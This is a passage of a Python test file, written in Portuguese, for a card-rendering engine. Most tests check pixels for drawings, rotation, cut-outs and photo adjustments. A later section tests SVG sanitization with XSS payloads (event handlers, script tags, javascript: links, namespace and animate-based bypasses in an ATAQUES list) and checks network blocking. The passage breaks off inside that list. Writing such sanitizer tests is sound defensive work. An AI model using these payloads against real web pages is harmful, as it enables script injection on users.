    canto = {"id": "p1", "tipo": "desenho", "x": 880, "y": -200, "l": 400, "a": 400, "svg": svg}
    pe = {"id": "p2", "tipo": "desenho", "x": -150, "y": 1200, "l": 300, "a": 300, "arquivo": "marca/elementos/selo.svg"}
    girado = {"id": "p3", "tipo": "desenho", "x": -100, "y": 500, "l": 200, "a": 200, "rot": 45, "svg": svg}
    pasta = _prj(tmp_path, [_card([canto, pe, girado], fundo={"tipo": "cor", "cor": "#ffffff"})])
    os.makedirs(os.path.join(pasta, "marca", "elementos"))
    with open(os.path.join(pasta, "marca", "elementos", "selo.svg"), "w", encoding="utf-8") as f:
        f.write(svg.replace("#ff0000", "#0000ff"))
    (saida,) = render.png(pasta)
    with Image.open(saida) as im:
        im = im.convert("RGB")
        assert im.size == (1080, 1350)
        assert _perto(im.getpixel((1070, 10)), (255, 0, 0)) and _perto(im.getpixel((890, 190)), (255, 0, 0))
        assert _perto(im.getpixel((870, 100)), (255, 255, 255)) and _perto(im.getpixel((1000, 210)), (255, 255, 255))
        assert _perto(im.getpixel((10, 1340)), (0, 0, 255)) and _perto(im.getpixel((140, 1210)), (0, 0, 255))
        assert _perto(im.getpixel((160, 1300)), (255, 255, 255))
        # o girado (losango de meia diagonal 141 em volta de x 0, y 600): a ponta passa de x 100, o canto some
        assert _perto(im.getpixel((120, 600)), (255, 0, 0)) and _perto(im.getpixel((20, 460)), (255, 255, 255))
    assert render.medir(pasta) == []     # desenho não é texto: medir passa por ele sem tropeçar


@pytest.mark.navegador
def test_recorte_fica_acima_do_texto(tmp_path):
    from motor import render
    caixa = {"x": 0, "y": 0, "l": 1080, "a": 1350}
    foto = dict(caixa, id="p1", tipo="foto", arquivo="fotos/x.jpg")
    texto = _texto("p2", "MMMMMMMM", tam=200, l=1080, x=0, y=500, cor="#000000", marca_texto="#000000")
    recorte = dict(caixa, id="p3", tipo="recorte", arquivo="fotos/x.jpg")
    pasta = _prj(tmp_path, [_card([foto, texto, recorte])])
    _imagem(os.path.join(pasta, "fotos", "x.jpg"), (540, 675), (128, 128, 128))
    pessoa = Image.new("RGBA", (540, 675), (0, 0, 0, 0))
    pessoa.paste((0, 255, 0, 255), (220, 220, 320, 455))  # no card: 440..640 x 440..910
    os.makedirs(os.path.join(pasta, "fotos", ".analise"))
    pessoa.save(os.path.join(pasta, "fotos", ".analise", "x.jpg.recorte.png"))
    (saida,) = render.png(pasta)
    with Image.open(saida) as im:
        im = im.convert("RGB")
        assert _perto(im.getpixel((540, 650)), (0, 255, 0))  # a pessoa por cima do texto
        assert _perto(im.getpixel((200, 650)), (0, 0, 0))  # o texto existe ali do lado
        assert _perto(im.getpixel((200, 100)), (128, 128, 128))  # a foto por baixo


@pytest.mark.navegador
def test_rotacao(tmp_path):
    from motor import render
    forma = {"id": "p1", "tipo": "forma", "forma": "ret", "x": 440, "y": 575, "l": 200, "a": 100, "cor": "#00ff00"}
    girada = dict(forma, rot=90)
    pasta = _prj(tmp_path, [_card([forma], "c1", fundo={"tipo": "cor", "cor": "#000000"}),
                            _card([girada], "c2", fundo={"tipo": "cor", "cor": "#000000"})])
    caixas = []
    for saida in render.png(pasta):
        with Image.open(saida) as im:
            verde = im.convert("RGB").split()[1].point(lambda v: 255 if v > 128 else 0)
            x0, y0, x1, y1 = verde.getbbox()
            caixas.append((x1 - x0, y1 - y0, (x0 + x1) / 2, (y0 + y1) / 2))
    (l0, a0, cx0, cy0), (l1, a1, cx1, cy1) = caixas
    assert (l0, a0) == (pytest.approx(200, abs=2), pytest.approx(100, abs=2))
    assert (l1, a1) == (pytest.approx(100, abs=2), pytest.approx(200, abs=2))
    assert (cx1, cy1) == (pytest.approx(cx0, abs=1), pytest.approx(cy0, abs=1))


@pytest.mark.navegador
def test_texto_girado_mede_caixa_alinhada(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([_texto("p1", "abc", tam=60, l=600), _texto("p2", "abc", tam=60, l=600, y=600, rot=90)])])
    med = render.medir(pasta)
    reto, girado = _medida(med, "p1"), _medida(med, "p2")
    assert (girado["l"], girado["a"]) == (pytest.approx(reto["a"], abs=1), pytest.approx(reto["l"], abs=1))
    # e grava a altura sem rotação
    assert projeto.ler(pasta)["cards"][0]["pecas"][1]["a"] == pytest.approx(reto["a"], abs=0.5)


@pytest.mark.navegador
def test_fundo_sem_texto_tira_so_as_letras(tmp_path):
    from motor import render
    texto = {"trechos": [{"t": "MMMM", "voz": "grita", "cor": "#000000"}], "tam": 200, "papel": "titulo"}
    tarja = {"id": "p1", "tipo": "tarja", "x": 100, "y": 100, "cor": "#ff0000", "pad": {"x": 0, "y": 0}, "texto": texto}
    solto = _texto("p2", "MMMM", tam=200, l=1000, x=40, y=800, cor="#000000")
    pasta = _prj(tmp_path, [_card([tarja, solto], fundo={"tipo": "cor", "cor": "#ffffff"})])
    with render.Sessao(pasta) as s:
        med = {m["peca"]: m for m in s.medir()}
        im = s.fundo_sem_texto("c1")
        (saida,) = s.png(str(tmp_path / "saida"))
    assert im.size == (1080, 1350)
    with Image.open(saida) as normal:
        normal = normal.convert("RGB")
        caixa = med["p2"]
        area = (int(caixa["x"]), int(caixa["y"]), int(caixa["x"] + caixa["l"]), int(caixa["y"] + caixa["a"]))
        assert normal.crop(area).convert("L").getextrema()[0] < 30  # tem letra preta
    assert im.convert("RGB").crop(area).convert("L").getextrema()[0] > 240  # sem letra
    t = med["p1"]
    assert _perto(im.convert("RGB").getpixel((int(t["x"] + 5), int(t["y"] + 5))), (255, 0, 0))  # tarja continua


def test_sem_chromium_pede_o_instalador(tmp_path):
    pasta = _prj(tmp_path, [_card([_texto("p1", "oi")])])
    env = dict(os.environ, PLAYWRIGHT_BROWSERS_PATH=str(tmp_path / "sem-navegador"))
    r = subprocess.run([sys.executable, CLI, "medir", pasta], capture_output=True, encoding="utf-8", env=env)
    assert r.returncode == 2
    assert "instalar.py" in r.stderr and "navegador" in r.stderr


# ---------------------------------------------------------------- ajustes de cor na foto

def _fundo(arquivo="fotos/f.png", **trat):
    f = {"tipo": "foto", "arquivo": arquivo}
    if trat:
        f["trat"] = trat
    return f


def _metades(caminho, esq, dir_):
    """Foto 1080 x 1350: metade esquerda numa cor, direita na outra."""
    img = Image.new("RGB", (1080, 1350), esq)
    img.paste(dir_, (540, 0, 1080, 1350))
    os.makedirs(os.path.dirname(caminho), exist_ok=True)
    img.save(caminho)


def _pixels(saidas, *pontos):
    """[(r, g, b) de cada ponto] de cada PNG."""
    r = []
    for s in saidas:
        with Image.open(s) as im:
            im = im.convert("RGB")
            r.append([im.getpixel(p) for p in pontos])
    return r


@pytest.mark.navegador
def test_saturacao_zero_da_cinza(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], fundo=_fundo(saturacao=0))])
    _imagem(os.path.join(pasta, "fotos", "f.png"), (1080, 1350), (0xc8, 0x32, 0x32))
    ((px,),) = _pixels(render.png(pasta), (540, 675))
    assert max(px) - min(px) <= 3, px


@pytest.mark.navegador
def test_brilho_clareia_e_escurece(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], "c1", fundo=_fundo(brilho=1.5)), _card([], "c2", fundo=_fundo(brilho=0.5))])
    _imagem(os.path.join(pasta, "fotos", "f.png"), (1080, 1350), (128, 128, 128))
    (claro,), (escuro,) = _pixels(render.png(pasta), (540, 675))
    assert min(claro) > 128 + 20 and max(escuro) < 128 - 20, (claro, escuro)


@pytest.mark.navegador
def test_contraste_afasta_do_cinza(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], "c1", fundo=_fundo()), _card([], "c2", fundo=_fundo(contraste=1.5))])
    _metades(os.path.join(pasta, "fotos", "f.png"), (0x60,) * 3, (0xa0,) * 3)
    (e0, d0), (e1, d1) = _pixels(render.png(pasta), (270, 675), (810, 675))
    assert d1[0] - e1[0] > d0[0] - e0[0] + 20


@pytest.mark.navegador
def test_sombras_so_mexe_no_escuro(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], "c1", fundo=_fundo()), _card([], "c2", fundo=_fundo(sombras=0.6))])
    _metades(os.path.join(pasta, "fotos", "f.png"), (0x30,) * 3, (0xd0,) * 3)
    (e0, d0), (e1, d1) = _pixels(render.png(pasta), (270, 675), (810, 675))
    assert e1[0] - e0[0] >= 15, (e0, e1)
    assert abs(d1[0] - d0[0]) <= 6, (d0, d1)


@pytest.mark.navegador
def test_realces_so_mexe_no_claro(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], "c1", fundo=_fundo()), _card([], "c2", fundo=_fundo(realces=-0.6))])
    _metades(os.path.join(pasta, "fotos", "f.png"), (0x30,) * 3, (0xd0,) * 3)
    (e0, d0), (e1, d1) = _pixels(render.png(pasta), (270, 675), (810, 675))
    assert d0[0] - d1[0] >= 15, (d0, d1)
    assert abs(e1[0] - e0[0]) <= 6, (e0, e1)


def _colorida(caminho):
    img = Image.new("RGB", (1080, 1350))
    img.putdata([((x * 7) % 256, (y * 3) % 256, ((x + y) * 5) % 256) for y in range(1350) for x in range(1080)])
    os.makedirs(os.path.dirname(caminho), exist_ok=True)
    img.save(caminho)


@pytest.mark.navegador
def test_padrao_nao_altera_a_foto(tmp_path):
    from motor import render
    padrao = {"saturacao": 1, "contraste": 1, "brilho": 1, "realces": 0, "sombras": 0,
              "escurecer": 0, "degrade": 0, "desfoque": 0}
    foto = {"id": "p1", "tipo": "foto", "x": 100, "y": 100, "l": 800, "a": 900, "arquivo": "fotos/f.png"}
    com = _prj(tmp_path, [_card([dict(foto, trat=padrao)], fundo=_fundo(**padrao))], nome="com")
    sem = _prj(tmp_path, [_card([foto], fundo=_fundo())], nome="sem")
    # o projeto sem o campo é gravado como seria antes desta tarefa: trat só com os três de sempre
    with open(os.path.join(sem, "projeto.json"), encoding="utf-8") as f:
        d = json.load(f)
    for t in (d["cards"][0]["fundo"]["trat"], d["cards"][0]["pecas"][0]["trat"]):
        for k in ("saturacao", "contraste", "brilho", "realces", "sombras"):
            del t[k]
    with open(os.path.join(sem, "projeto.json"), "w", encoding="utf-8") as f:
        json.dump(d, f)
    for pasta in (com, sem):
        _colorida(os.path.join(pasta, "fotos", "f.png"))
    (a,), (b,) = render.png(com), render.png(sem)
    with Image.open(a) as ia, Image.open(b) as ib:
        assert ia.tobytes() == ib.tobytes()
    with render.Sessao(com) as s:
        filtros = s._pagina().evaluate(
            "() => [...document.querySelectorAll('.card img')].map(e => e.style.filter).filter(Boolean)")
    assert filtros == []


@pytest.mark.navegador
def test_escurecer_vem_depois_dos_ajustes(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], fundo=_fundo(brilho=2, escurecer=0.5))])
    _imagem(os.path.join(pasta, "fotos", "f.png"), (1080, 1350), (255, 255, 255))
    ((px,),) = _pixels(render.png(pasta), (540, 675))
    assert all(110 <= v <= 145 for v in px), px


def _recorte_sintetico(pasta, nome="x.jpg", cor=(220, 30, 30, 255)):
    pessoa = Image.new("RGBA", (540, 675), (0, 0, 0, 0))
    pessoa.paste(cor, (220, 220, 320, 455))  # no card: 440..640 x 440..910
    os.makedirs(os.path.join(pasta, "fotos", ".analise"), exist_ok=True)
    caminho = os.path.join(pasta, "fotos", ".analise", nome + ".recorte.png")
    pessoa.save(caminho)
    return "fotos/.analise/%s.recorte.png" % nome


@pytest.mark.navegador
def test_recorte_herda_ajustes(tmp_path):
    from motor import render
    caixa = {"x": 0, "y": 0, "l": 1080, "a": 1350}
    recorte = dict(caixa, id="p1", tipo="recorte", arquivo="fotos/x.jpg")
    outra = dict(caixa, id="p1", tipo="recorte", arquivo="fotos/x.jpg")
    pasta = _prj(tmp_path, [_card([recorte], "c1", fundo=_fundo("fotos/x.jpg", saturacao=0, escurecer=0.5)),
                            _card([outra], "c2", fundo=_fundo("fotos/y.jpg", saturacao=0))])
    _imagem(os.path.join(pasta, "fotos", "x.jpg"), (540, 675), (40, 160, 40))
    _imagem(os.path.join(pasta, "fotos", "y.jpg"), (540, 675), (40, 160, 40))
    _recorte_sintetico(pasta)
    (cinza, fundo), (colorido, _) = _pixels(render.png(pasta), (540, 650), (100, 100))
    assert max(cinza) - min(cinza) <= 3, cinza  # o recorte também perdeu a cor
    assert cinza[0] > 55  # sem a película de escurecer (o vermelho em cinza é ~ 70; com ela seria ~ 35)
    assert max(fundo) - min(fundo) <= 3 and max(fundo) < 80  # o fundo cinza (~ 124) e escurecido (~ 62)
    assert _perto(colorido, (220, 30, 30), tol=3)  # outro arquivo: o recorte não herda nada


@pytest.mark.navegador
def test_ajustes_em_outras_escalas(tmp_path):
    from motor import render
    pasta = _prj(tmp_path, [_card([], fundo=_fundo(saturacao=0, sombras=0.6, desfoque=4))])
    _metades(os.path.join(pasta, "fotos", "f.png"), (0x30, 0x10, 0x10), (0xd0, 0xd0, 0x40))
    with render.Sessao(pasta) as s:
        (um,) = s.png(str(tmp_path / "um"))
        (meio,) = s.png(str(tmp_path / "meio"), escala=0.5)
        (dois,) = s.png(str(tmp_path / "dois"), escala=2)
    (e1, d1), = _pixels([um], (270, 675), (810, 675))
    (e05, d05), = _pixels([meio], (135, 337), (405, 337))
    (e2, d2), = _pixels([dois], (540, 1350), (1620, 1350))
    for e, d in ((e1, d1), (e05, d05), (e2, d2)):
        assert max(e) - min(e) <= 3 and max(d) - min(d) <= 3
    for e, d in ((e05, d05), (e2, d2)):
        assert abs(e[0] - e1[0]) <= 3 and abs(d[0] - d1[0]) <= 3


@pytest.mark.navegador
def test_duas_fotos_no_card_nao_misturam_ajustes(tmp_path):
    from motor import render
    esq = {"id": "p1", "tipo": "foto", "x": 0, "y": 0, "l": 540, "a": 1350, "arquivo": "fotos/f.png",
           "trat": {"sombras": 1}}
    dir_ = dict(esq, id="p2", x=540, trat={"realces": -1})
    pasta = _prj(tmp_path, [_card([esq, dir_])])
    _imagem(os.path.join(pasta, "fotos", "f.png"), (540, 1350), (0x30, 0x30, 0x30))
    ((e, d),) = _pixels(render.png(pasta), (270, 675), (810, 675))
    assert e[0] > 0x30 + 15  # sombras clareou a da esquerda
    assert abs(d[0] - 0x30) <= 6  # realces não mexe no escuro da direita


# ---------------------------------------------------------------- recorte sob demanda

def _projeto_com_recorte(tmp_path, nome="prj"):
    caixa = {"x": 0, "y": 0, "l": 1080, "a": 1350}
    recorte = dict(caixa, id="p1", tipo="recorte", arquivo="fotos/x.jpg")
    pasta = _prj(tmp_path, [_card([], "c1"), _card([recorte], "c2", fundo=_fundo("fotos/x.jpg"))], nome=nome)
    _imagem(os.path.join(pasta, "fotos", "x.jpg"), (540, 675), (128, 128, 128))
    return pasta


@pytest.mark.navegador
def test_recorte_que_falta_e_gerado(tmp_path, monkeypatch):
    from motor import foto, render
    chamadas = []

    def duble(pasta_prj, arquivo):
        chamadas.append(arquivo)
        return _recorte_sintetico(pasta_prj, os.path.basename(arquivo), cor=(0, 255, 0, 255))

    monkeypatch.setattr(foto, "recorte", duble)
    pasta = _projeto_com_recorte(tmp_path)
    _, segundo = render.png(pasta)
    assert chamadas == ["fotos/x.jpg"]
    with Image.open(segundo) as im:
        assert _perto(im.convert("RGB").getpixel((540, 650)), (0, 255, 0))
    with render.Sessao(pasta) as s:
        s.png(str(tmp_path / "de novo"))
    assert chamadas == ["fotos/x.jpg"]


@pytest.mark.navegador
def test_recorte_sem_pessoa_da_erro_claro(tmp_path, monkeypatch):
    from motor import foto, render
    monkeypatch.setattr(foto, "recorte", lambda pasta_prj, arquivo: None)
    pasta = _projeto_com_recorte(tmp_path)
    with pytest.raises(render.ErroRender) as e:
        render.png(pasta)
    assert "fotos/x.jpg" in str(e.value) and "card 2" in str(e.value)


def test_recorte_com_erro_de_foto_vira_erro_de_render(tmp_path, monkeypatch):
    from motor import foto, render

    def quebra(pasta_prj, arquivo):
        raise foto.ErroFoto("não consegui abrir x.jpg: exporte a foto em JPG")

    monkeypatch.setattr(foto, "recorte", quebra)
    pasta = _projeto_com_recorte(tmp_path)
    with pytest.raises(render.ErroRender) as e:
        render.png(pasta)
    assert "não consegui abrir x.jpg" in str(e.value)


# ---------------------------------------------------------------- marca dentro do projeto

@pytest.mark.navegador
def test_logo_da_marca_desenha(tmp_path):
    from motor import marca, render
    origem = os.path.join(str(tmp_path), "logo.png")
    _imagem(origem, (200, 100), (255, 0, 0))
    pasta_marca = marca.salvar(marca.completar(
        {"nome": "Teste", "assinatura": {"tipo": "logo", "arquivo": origem, "posicao": "inf_dir"}}))
    _imagem(os.path.join(pasta_marca, "elementos", "bola.png"), (100, 100), (0, 0, 255))
    logo = {"id": "p1", "tipo": "desenho", "x": 100, "y": 100, "l": 400, "a": 200, "arquivo": "marca/logo.png"}
    bola = {"id": "p2", "tipo": "foto", "x": 600, "y": 600, "l": 200, "a": 200, "arquivo": "marca/elementos/bola.png"}
    pasta = _prj(tmp_path, [_card([logo, bola], fundo={"tipo": "cor", "cor": "#ffffff"})])
    marca.aplicar(pasta, "Teste")
    (saida,) = render.png(pasta)
    with Image.open(saida) as im:
        im = im.convert("RGB")
        assert _perto(im.getpixel((300, 200)), (255, 0, 0))
        assert _perto(im.getpixel((700, 700)), (0, 0, 255))


# ---------------------------------------------------------------- recorte igual à foto de origem

def _quadrado(pasta, cor, nome="x.jpg"):
    """Recorte sintético: a mesma cor da foto, opaco num quadrado central (no card: 340..740 x 475..875)."""
    pessoa = Image.new("RGBA", (540, 675), (0, 0, 0, 0))
    pessoa.paste(cor + (255,), (170, 237, 370, 437))
    os.makedirs(os.path.join(pasta, "fotos", ".analise"), exist_ok=True)
    pessoa.save(os.path.join(pasta, "fotos", ".analise", nome + ".recorte.png"))


def _com_recorte(tmp_path, trat, cor=(200, 120, 60), alto=False, pecas_meio=(), nome="prj"):
    caixa = {"x": 0, "y": 0, "l": 1080, "a": 1350}
    recorte = dict(caixa, id="p9", tipo="recorte", arquivo="fotos/x.jpg")
    pasta = _prj(tmp_path, [_card(list(pecas_meio) + [recorte], fundo=dict(_fundo("fotos/x.jpg"), trat=trat))],
                 nome=nome)
    _imagem(os.path.join(pasta, "fotos", "x.jpg"), (540, 675), cor)
    if alto:  # quadrado alto, do topo ao pé do card
        pessoa = Image.new("RGBA", (540, 675), (0, 0, 0, 0))
        pessoa.paste(cor + (255,), (220, 0, 320, 675))  # no card: 440..640, altura toda
        os.makedirs(os.path.join(pasta, "fotos", ".analise"), exist_ok=True)
        pessoa.save(os.path.join(pasta, "fotos", ".analise", "x.jpg.recorte.png"))
    else:
        _quadrado(pasta, cor)
    return pasta


def _iguais(a, b, tol):
    return all(abs(x - y) <= tol for x, y in zip(a, b))


# forma preta embaixo do recorte: se a pessoa não for desenhada, aparece o preto
_PRETO = {"id": "p1", "tipo": "forma", "forma": "ret", "x": 340, "y": 0, "l": 400, "a": 1350, "cor": "#000000"}


@pytest.mark.navegador
def test_recorte_acompanha_o_escurecer(tmp_path):
    from motor import render
    pasta = _com_recorte(tmp_path, {"escurecer": 0.5}, pecas_meio=[_PRETO])
    ((dentro, fora),) = _pixels(render.png(pasta), (540, 675), (100, 675))
    assert _iguais(dentro, fora, 3), (dentro, fora)
    assert fora[0] < 120  # a foto está mesmo escurecida


@pytest.mark.navegador
def test_recorte_acompanha_o_degrade(tmp_path):
    from motor import render
    pasta = _com_recorte(tmp_path, {"degrade": 0.8}, alto=True, pecas_meio=[_PRETO])
    ((pe, pe_fora, topo, topo_fora),) = _pixels(render.png(pasta), (540, 1330), (100, 1330), (540, 20), (100, 20))
    assert _iguais(pe, pe_fora, 4), (pe, pe_fora)
    assert _iguais(topo, topo_fora, 4), (topo, topo_fora)
    assert pe_fora[0] < topo_fora[0] - 60  # o degradê está mesmo lá embaixo


@pytest.mark.navegador
def test_recorte_herda_a_cor_e_o_lado(tmp_path):
    """O recorte desenha a foto tratada: a película na cor pedida e o degradê partindo da mesma borda."""
    from motor import render
    cor = (200, 200, 200)
    azul = _com_recorte(tmp_path, {"escurecer": 0.5, "cor": AZUL}, cor=cor, pecas_meio=[_PRETO], nome="azul")
    ((dentro, fora),) = _pixels(render.png(azul), (540, 675), (100, 675))
    assert _iguais(dentro, fora, 3), (dentro, fora)
    assert fora[2] > fora[0] + 40, fora   # a película é azul, não preta
    cima = _com_recorte(tmp_path, {"degrade": 0.8, "degrade_de": "cima", "cor": AZUL}, cor=cor, alto=True,
                        pecas_meio=[_PRETO], nome="cima")
    ((pe, pe_fora, topo, topo_fora),) = _pixels(render.png(cima), (540, 1330), (100, 1330), (540, 20), (100, 20))
    assert _iguais(pe, pe_fora, 4), (pe, pe_fora)
    assert _iguais(topo, topo_fora, 4), (topo, topo_fora)
    assert topo_fora[0] < pe_fora[0] - 60 and topo_fora[2] > topo_fora[0] + 40, (topo_fora, pe_fora)


@pytest.mark.navegador
def test_recorte_continua_cobrindo_o_texto(tmp_path):
    from motor import render
    texto = _texto("p2", "MMMMMMMM", tam=200, l=1080, x=0, y=500, cor="#000000", marca_texto="#000000")
    pasta = _com_recorte(tmp_path, {"escurecer": 0.5, "desfoque": 6}, pecas_meio=[texto])
    ((pessoa, letra, foto),) = _pixels(render.png(pasta), (540, 650), (200, 650), (100, 1200))
    assert _iguais(pessoa, foto, 4), (pessoa, foto)  # a pessoa (tratada igual à foto) por cima do texto
    assert _perto(letra, (0, 0, 0))  # o texto existe ali do lado


@pytest.mark.navegador
def test_recorte_sem_tratamento_nao_muda(tmp_path):
    from motor import render
    cor = (200, 120, 60)
    com = _com_recorte(tmp_path, {}, cor=cor, nome="com")
    # referência: a mesma imagem como fundo com outro nome, então o recorte não acha foto de origem
    ref = _com_recorte(tmp_path, {}, cor=cor, nome="ref")
    shutil.copy(os.path.join(ref, "fotos", "x.jpg"), os.path.join(ref, "fotos", "outra.jpg"))
    d = projeto.ler(ref)
    d["cards"][0]["fundo"]["arquivo"] = "fotos/outra.jpg"
    projeto.gravar(ref, d)
    _colorida(os.path.join(com, "fotos", "x.jpg"))
    _colorida(os.path.join(ref, "fotos", "outra.jpg"))
    (a,), (b,) = render.png(com), render.png(ref)
    with Image.open(a) as ia, Image.open(b) as ib:
        assert ia.tobytes() == ib.tobytes()


@pytest.mark.navegador
def test_degrade_do_recorte_fica_na_caixa_da_foto(tmp_path):
    from motor import render
    # a foto é uma peça (100..900 x 200..1200); o recorte é menor e fica noutra caixa (300..700 x 600..1100)
    cor = (200, 120, 60)
    foto = {"id": "p1", "tipo": "foto", "x": 100, "y": 200, "l": 800, "a": 1000, "arquivo": "fotos/x.jpg",
            "trat": {"degrade": 0.8}}
    preto = {"id": "p2", "tipo": "forma", "forma": "ret", "x": 400, "y": 600, "l": 200, "a": 500, "cor": "#000000"}
    recorte = {"id": "p3", "tipo": "recorte", "x": 300, "y": 600, "l": 400, "a": 500, "arquivo": "fotos/x.jpg"}
    pasta = _prj(tmp_path, [_card([foto, preto, recorte], fundo={"tipo": "cor", "cor": "#ffffff"})])
    _imagem(os.path.join(pasta, "fotos", "x.jpg"), (800, 1000), cor)
    pessoa = Image.new("RGBA", (800, 1000), (0, 0, 0, 0))
    pessoa.paste(cor + (255,), (200, 0, 600, 1000))  # no card: 400..600 x 600..1100
    os.makedirs(os.path.join(pasta, "fotos", ".analise"))
    pessoa.save(os.path.join(pasta, "fotos", ".analise", "x.jpg.recorte.png"))
    ((d1, f1, d2, f2),) = _pixels(render.png(pasta), (500, 1090), (200, 1090), (500, 900), (200, 900))
    assert _iguais(d1, f1, 4), (d1, f1)
    assert _iguais(d2, f2, 4), (d2, f2)
    assert f1[0] < f2[0] - 30  # o degradê da foto escurece mais embaixo


# ---------------------------------------------------------------- segurança do desenho

def _sessao_com_svg(tmp_path, svg):
    peca = {"id": "p1", "tipo": "desenho", "x": 100, "y": 100, "l": 400, "a": 400, "svg": svg}
    return _prj(tmp_path, [_card([peca], fundo={"tipo": "cor", "cor": "#ffffff"})])


@pytest.mark.navegador
def test_svg_com_onerror_nao_executa(tmp_path):
    from motor import render
    svg = ('<svg xmlns="http://www.w3.org/2000/svg"><image href="nao-existe.png" '
           'onerror="document.title=\'executou\'"/></svg>')
    with render.Sessao(_sessao_com_svg(tmp_path, svg)) as s:
        pagina = s._pagina()
        pagina.wait_for_timeout(200)
        assert pagina.title() == "carrossel maravi"
        assert pagina.evaluate("() => document.querySelectorAll('.peca [onerror]').length") == 0


@pytest.mark.navegador
def test_svg_script_e_foreignobject_sao_removidos(tmp_path):
    from motor import render
    svg = ('<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" ONLOAD="x()">'
           '<script>document.title="executou"</script>'
           '<foreignObject width="10" height="10"><div xmlns="http://www.w3.org/1999/xhtml">oi</div></foreignObject>'
           '<a xlink:href="javascript:alert(1)"><rect width="10" height="10"/></a>'
           '<a href=" DATA:text/html,oi"><rect width="10" height="10"/></a>'
           '<iframe/><object/><embed/><rect width="10" height="10"/></svg>')
    with render.Sessao(_sessao_com_svg(tmp_path, svg)) as s:
        r = s._pagina().evaluate("""() => {
            const p = document.querySelector('.peca[data-id="p1"]');
            const nomes = [...p.querySelectorAll('*')].map(e => e.localName.toLowerCase());
            const attrs = [...p.querySelectorAll('*')].flatMap(e => [...e.attributes].map(a => a.name + '=' + a.value));
            return {nomes, attrs, titulo: document.title};
        }""")
    for proibido in ("script", "foreignobject", "iframe", "object", "embed"):
        assert proibido not in r["nomes"], r["nomes"]
    assert not any(a.lower().startswith("on") for a in r["attrs"]), r["attrs"]
    assert not any("javascript:" in a or "text/html" in a.lower() for a in r["attrs"]), r["attrs"]
    assert "rect" in r["nomes"] and r["titulo"] == "carrossel maravi"


@pytest.mark.navegador
def test_svg_normal_desenha_igual(tmp_path):
    from motor import render
    svg = ('<svg viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg"><defs>'
           '<linearGradient id="g" x1="0" x2="1" y1="0" y2="0"><stop offset="0" stop-color="#ff0000"/>'
           '<stop offset="1" stop-color="#0000ff"/></linearGradient></defs>'
           '<rect width="100" height="100" fill="url(#g)"/></svg>')
    sem_ns = '<svg viewBox="0 0 10 10"><rect width="10" height="10" fill="#00ff00"/></svg>'
    p1 = {"id": "p1", "tipo": "desenho", "x": 100, "y": 100, "l": 400, "a": 400, "svg": svg}
    p2 = {"id": "p2", "tipo": "desenho", "x": 600, "y": 600, "l": 200, "a": 200, "svg": sem_ns}
    pasta = _prj(tmp_path, [_card([p1, p2], fundo={"tipo": "cor", "cor": "#ffffff"})])
    ((esq, dir_, verde),) = _pixels(render.png(pasta), (105, 300), (495, 300), (700, 700))
    assert esq[0] > 230 and esq[2] < 25, esq
    assert dir_[2] > 230 and dir_[0] < 25, dir_
    assert _perto(verde, (0, 255, 0))


@pytest.mark.navegador
def test_rede_bloqueada(tmp_path):
    from motor import render
    svg = '<svg xmlns="http://www.w3.org/2000/svg"><image href="http://127.0.0.1:9/x.png" width="10" height="10"/></svg>'
    with render.Sessao(_sessao_com_svg(tmp_path, svg)) as s:
        s.png(str(tmp_path / "saida"))
        assert s._pagina().evaluate("() => document.querySelectorAll('.peca image[href]').length") == 0
        assert s.rede["bloqueados"] == 0  # o link http do svg nem chegou a virar pedido
        # o que escapar da página (aqui, uma navegação) é cortado na rota
        outra = s._pagina().context.new_page()
        with pytest.raises(Exception):
            outra.goto("http://127.0.0.1:9/x.png")
        assert s.rede["bloqueados"] >= 1
        assert s.rede["liberados"] >= 3  # a página, card.css e card.js (arquivos locais)


def test_render_nao_usa_a_flag(tmp_path, monkeypatch):
    from playwright.sync_api._generated import BrowserType
    from motor import render
    vistos = []
    original = BrowserType.launch

    def espiao(self, *a, **kw):
        vistos.append(kw.get("args") or [])
        return original(self, *a, **kw)

    monkeypatch.setattr(BrowserType, "launch", espiao)
    with render.Sessao(_sessao_com_svg(tmp_path, "<svg/>")):
        pass
    assert vistos and not any("allow-file-access" in arg for args in vistos for arg in args)



# ---------------------------------------------------------------- ataques ao svg do desenho

@pytest.fixture
def escuta():
    """Escuta TCP local numa porta livre: guarda a primeira linha de cada conexão (HTTP ou WebSocket)."""
    srv = socket.socket()
    srv.bind(("127.0.0.1", 0))
    srv.listen(16)
    srv.settimeout(0.2)
    recebido = []
    parar = threading.Event()

    def laco():
        while not parar.is_set():
            try:
                c, _ = srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            c.settimeout(1)
            try:
                recebido.append(c.recv(300).decode(errors="replace").splitlines()[0])
            except Exception:
                recebido.append("conexão")
            c.close()

    t = threading.Thread(target=laco, daemon=True)
    t.start()
    yield {"porta": srv.getsockname()[1], "recebido": recebido}
    parar.set()
    t.join(2)
    srv.close()


_NS = 'xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink"'
# os ataques da revisão: {JS} roda script; {SEG} é uma imagem vermelha fora do projeto; {TXT} um texto fora dele
ATAQUES = {
    "mixed_case_onerror": '<svg {NS}><image href="x.png" OnErRoR="{JS}"/></svg>',
    "namespaced_onload": '<svg {NS} xmlns:e="http://www.w3.org/2000/svg" e:onload="{JS}"><rect width="5" height="5"/></svg>',
    "xhtml_ns_handler": '<svg {NS} xmlns:h="http://www.w3.org/1999/xhtml"><h:img src="x" onerror="{JS}"/></svg>',
    "xhtml_script": '<svg {NS}><h:script xmlns:h="http://www.w3.org/1999/xhtml">{JS}</h:script></svg>',
    "animate_href_js": '<svg {NS}><a id="a"><rect width="400" height="400"/><animate attributeName="href" '
                       'to="javascript:{JS}" dur="0.01s" fill="freeze"/></a></svg>',
    "set_onload": '<svg {NS}><rect width="5" height="5"><set attributeName="onclick" to="{JS}"/></rect>'
                  '<set attributeName="onload" to="{JS}"/></svg>',
    "animate_onbegin": '<svg {NS}><rect width="5" height="5"><animate attributeName="x" from="0" to="1" dur="0.01s" '
                       'onbegin="{JS}" onend="{JS}"/></rect></svg>',
